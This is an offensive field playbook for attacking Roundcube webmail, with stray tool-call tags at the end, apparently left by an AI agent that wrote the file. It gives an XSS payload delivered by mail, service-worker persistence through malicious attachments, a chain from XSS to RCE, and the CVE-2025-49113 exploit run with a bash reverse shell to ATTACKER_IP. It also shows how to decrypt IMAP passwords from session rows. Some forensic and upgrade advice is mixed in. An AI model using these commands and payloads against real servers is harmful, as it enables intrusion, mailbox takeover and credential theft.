# Roundcube Webmail Field Playbook

## Scope & prerequisites

| Item | Requirement |
|---|---|
| Target | Roundcube webmail vhost (e.g. `mail.example.tld`) |
| Access (XSS/RCE sections) | Valid mailbox credentials on the target instance |
| Access (session-decryption section) | Server-side DB access to the Roundcube session store **and** read access to `config/config.inc.php` (`des_key`, `cipher_method`) |
| IMAP enumeration | Separately authorized; Roundcube is only the web client |
| Version baseline | Do not trust the displayed major/minor — distribution packages backport fixes. Confirm the package build and enabled plugins. |

## Fingerprinting the installation

**When to use:** First action on any Roundcube vhost, before choosing a test boundary. Establishes version, app path, plugin set, and whether the instance is patched.

1. Pull the landing page and look for the app's self-reported version and any client-side version string.
2. Confirm the install path and locate the main config file.
3. Read the version and patch level, then map plugins and optional subsystems.

```bash
curl -sk https://mail.example.tld/ | grep -Eio 'roundcube|rcversion[^,;]*'
```

```bash
# default container / VM app path
ls -la /var/www/html/roundcube
ls -la /var/www/html/roundcube/config/config.inc.php
```

4. Enumerate the live configuration surface from the app root (plugins, virtual-user query, sieve, session backend):

```bash
cd /var/www/html/roundcube
rg -n "plugins|virtuser_query|markasjunk|managesieve|modoboa|session" config/ plugins/
```

5. Treat major/minor version alone as insufficient. Determine the vendor or distribution patch level before declaring a CVE applicable.

---

## Mail-delivered XSS via HTML desanitization

**When to use:** Authenticated mailbox available and the target is at or below 1.5.7 or 1.6.7. Used to gain JavaScript execution in the authenticated webmail origin simply by viewing a message.

**Precondition:** affected versions = 1.5.7 and earlier, 1.6.7 and earlier. Later releases are not vulnerable to this path.

1. Understand the primitive: `message_body()` sanitizes the HTML, then passes the result to `html4inline()`, which re-parses legacy `<body>` attributes with regular expressions. An unbalanced quote introduced at this post-sanitization stage turns inert text into an event handler.
2. Target an event handler whose animation already exists in Roundcube's own CSS, so no external asset is required — merely viewing the message fires it.

```html
<body onanimationstart="alert(document.domain)">
```

3. Deliver as a corpus, not a single payload — HTML, SVG, CSS, `text/enriched`, TNEF (`winmail.dat`), and unusual attachment MIME types.
4. Compare raw MIME against the final DOM. Any attribute or URL that appears *after* sanitization ran is the finding.
5. For 1.7 deployments, confirm only the mandatory `public_html/` entry point is exposed, and that unused plugins are disabled.

### Unsafe attachment handling and service-worker persistence

**When to use:** Same version window as above, and the objective is persistence rather than a one-shot alert.

**Precondition:** affected versions = 1.5.7 and earlier, 1.6.7 and earlier. Requires the victim to interact with the message pane.

1. Send an attachment with an active MIME type. The CSS filtering weakness can leak the message/attachment identifier and create a large overlay link.
2. After the victim clicks the message pane, the attacker-controlled attachment opens as active content.
3. Note the escalation: a JavaScript attachment is same-origin and served from a root-level query-string route, so it can register itself as a **service worker with broad scope**.
4. Verify persistence: in browser developer tools, inspect `Application → Service Workers` and `Storage`. An unexpected worker controlling the Roundcube origin means persistent compromise across page loads and browser restarts.
5. Fetch the attachment directly with the authenticated session and inspect the response headers:

```bash
# Repeat with the authenticated attachment URL copied from the test mailbox
curl -sk -b roundcube.cookies -D - -o /dev/null \
'https://mail.example.tld/?_task=mail&_action=get&_mbox=INBOX&_uid=UID&_part=PART'
```

6. Active types must not be rendered inline without a restrictive CSP; absence of `Content-Disposition: attachment` / `Content-Security-Policy` on an active type is the defect.

---

## Pivot: browser-origin JavaScript to server-side RCE

**When to use:** After confirming any XSS in the Roundcube origin. Do not stop at `alert(1)` — the origin holds mail, contacts, CSRF tokens, and credential input.

1. From the message frame, traverse the DOM to reach the parent application context.
2. Read messages, contacts, and any CSRF token exposed to the page.
3. Observe credential and 2FA input fields in the UI.
4. Reuse the victim's authenticated session plus the CSRF token to drive the authenticated RCE path below (see CVE-2025-49113). This is the documented intrusion chain: message → desanitization XSS → in-browser stealer → session/CSRF reuse → PHP deserialization RCE.
5. Forensically, hunt for a dropped web shell under `plugins/newmail_notifier/mail_preview.php`, which typically copies timestamps from a legitimate plugin. Compare files in writable plugin directories against the deployed package.
6. Expect deferred triggers (tab changes, mouse exit, logout) used to retry exploitation, and session deletion used to reduce evidence. Correlate unexpected outbound browser requests with settings-upload requests.

---

## Authenticated RCE via PHP object deserialization (CVE-2025-49113)

**When to use:** Target is Roundcube before 1.5.10, or 1.6.x before 1.6.11, and you hold valid credentials.

**Preconditions:**
- Affected versions: `< 1.5.10`; `1.6.x < 1.6.11`.
- Requires valid Roundcube credentials and a reachable UI URL (e.g. `http://mail.target.tld`).
- Post-authentication by design.

**Root cause:** the `_from` parameter in `program/actions/settings/upload.php` is not validated, allowing attacker-controlled data to be injected into data Roundcube later unserializes, yielding gadget-chain execution and RCE in the web context.

1. Confirm the version is inside the affected window (see Fingerprinting).
2. Obtain the public PoC, which automates session handling, gadget crafting, and the upload flow.

```bash
git clone https://github.com/hakaioffsec/CVE-2025-49113-exploit.git
php CVE-2025-49113.php http://mail.target.tld USER PASS CMD
```

3. Validate with a harmless command first, then a blind timing proof, since output is often blind:

```bash
# examples
php CVE-2025-49113.php http://mail.target.tld user 'pass' "id"
# blind timing proof
time php CVE-2025-49113.php http://mail.target.tld user 'pass' "sleep 5"
```

4. Establish an interactive channel only after RCE is proven:

```bash
nc -nvlp 443
php CVE-2025-49113.php http://mail.target.tld user 'pass' \
"bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1'"
```

5. Characterize the execution context, do not assume it: the resulting process inherits the account and confinement of the PHP/web worker. Container indicators such as `/.dockerenv` and private bridge routes help characterize the environment but are not universal.

---

## Post-exploitation: recovering IMAP passwords from Roundcube sessions

**When to use:** You have filesystem/DB access to the Roundcube host *and* read access to `des_key` / `cipher_method`. Converts a session-store compromise into mail account credentials.

**Preconditions:**
- Session-backend access to the Roundcube session store.
- Read access to `config/config.inc.php` for the DSN, `des_key`, and `cipher_method`.
- A matching key/cipher pair for the rows you decrypt. The default cipher is historically `DES-EDE3-CBC`, but `cipher_method` is configurable (e.g. `AES-256-CBC`) — never assume 3DES.
- Session rows may hold other users' credentials; decrypt multiple entries.

1. Read the DSN, encryption key, and cipher configuration:

```
$config['db_dsnw'] = 'mysql://roundcube:DB_PASS@localhost/roundcube';
$config['des_key'] = 'rcmail-!24ByteDESkey*Str'; // 24‑byte key (3DES)
```

2. Connect with the DSN credentials and inspect the session schema before querying — the key column is `sess_id` in some schemas, and `session.vars` may hold base64-encoded PHP session state rather than directly readable serialized text. Limit rows and do not record complete session values or live credentials.

```bash
mysql -u roundcube -p roundcube
# or: mysql -u roundcube -pDB_PASS roundcube
```

```sql
SHOW COLUMNS FROM session;
SELECT sess_id, created, changed, vars FROM session LIMIT 5\G
```

3. Locate the password field. Field naming differs by version and handler (`_password` vs `password`), so inspect the decoded state rather than guessing:

```bash
printf '%s' 'BASE64_SESSION_VARS_VALUE' | base64 -d | tr ';' '\n' | grep -i password
```

4. Decrypt using Roundcube's own helper, which uses the same `rcmail->decrypt()` logic and the configured `des_key`:

```bash
cd /var/www/html/roundcube
./bin/decrypt.sh CIPHERTEXT_BASE64
# -> prints plaintext
```

5. Manual decryption, if the helper is unavailable. Ciphertext format is `Base64( IV(8B) || CT )`; algorithm 3DES-CBC, 24-byte key, PKCS#7 padding.

```python
from base64 import b64decode
iv_ct = b64decode('hcVCSNXOYgUXvhArn1a1OHJtDck+CFME')
iv, ct = iv_ct[:8], iv_ct[8:]
print(iv.hex(), ct.hex())
# decrypt(ct) with key = $config['des_key'], IV = iv
```

6. Feed only the ciphertext to the decrypt routine — not the entire `vars` value.
7. Validate recovered credentials against the mail service (the password is only useful if still valid there).
8. To claim SSH or host-account access, obtain separate evidence: a distinct password received in a mailbox plus a successful authorized login.

**Common locations:** session table `session` (the `users` table maps login names to IDs); config at `/var/www/html/roundcube/config/config.inc.php`.

---

## Configuration and protocol attack surface (recent 1.6 / 1.7 fixes)

**When to use:** You already have filesystem access and are choosing which subsystem to test next, or you are running a regression pass on a hardened build.

**Precondition:** these issues were fixed across recent 1.6 and 1.7 releases; as of September 2026 upstream fixes had reached 1.6.19 and 1.7.4. Validate the actual patch level, not the displayed version.

| Surface | Test focus | What to observe |
|---|---|---|
| `virtuser_query` identity/session logic | Login-controlled values processed before authentication; Redis/memcache session handling exposing file-operation primitives | Escape the value with the real database mode; check whether an unauthenticated client can influence server-side session fields |
| Command/code bridges | LDAP autovalues; `markasjunk` `cmd_learn` driver connecting user-controlled data to evaluation or shell execution | Inspect configured command, placeholder quoting, and web worker filesystem permissions |
| Protocol framing | Mail search reaching IMAP with a LITERAL+ byte-count desync; ManageSieve rule names reaching generated Sieve source | Test CR/LF rejection, multibyte lengths, literal sizes at the final protocol layer, not just HTTP |
| Server-side fetches | CSS proxy and remote-content protections bypassed via alternative host representations | Test DNS aliases, trailing-dot names, IPv6-mapped IPv4, CGNAT `100.64.0.0/10`, link-local IPv6 `fe80::/10`; resolve and normalize the destination before applying allow/deny |
| Complex mail formats | Plain-text rendering, TNEF metadata, `text/enriched`, SVG animation, attachment MIME warnings | Keep these in the regression corpus even when HTML mail appears safe; these have produced XSS and resource-exhaustion bugs |

**When to use (upgrade):** As part of remediation advice. Upgrade to the newest supported release rather than stopping at the minimum version that fixed one vulnerability. For 1.7, expose only the mandatory `public_html/` entry point and disable unused plugins.

---

## Completion checklist

| Check | Evidence to capture |
|---|---|
| Version and patch level | `rcversion` string, package build, plugin list |
| Rendering-pipeline XSS | Raw MIME vs final DOM diff; post-sanitization attributes/URLs |
| Attachment handling | Response headers for active MIME types; presence of a service worker in `Application → Service Workers` |
| Origin-to-server pivot | CSRF token access, session reuse, dropped plugin files vs package diff |
| RCE | `id` output or `sleep N` timing delta; identity of the PHP/web worker account |
| Credential recovery | Decrypted session password validated against the mail service; separate proof for non-mail access |
]<]minimax[>[</content>]<]minimax[>[</invoke>
]<]minimax[>[</tool_call>
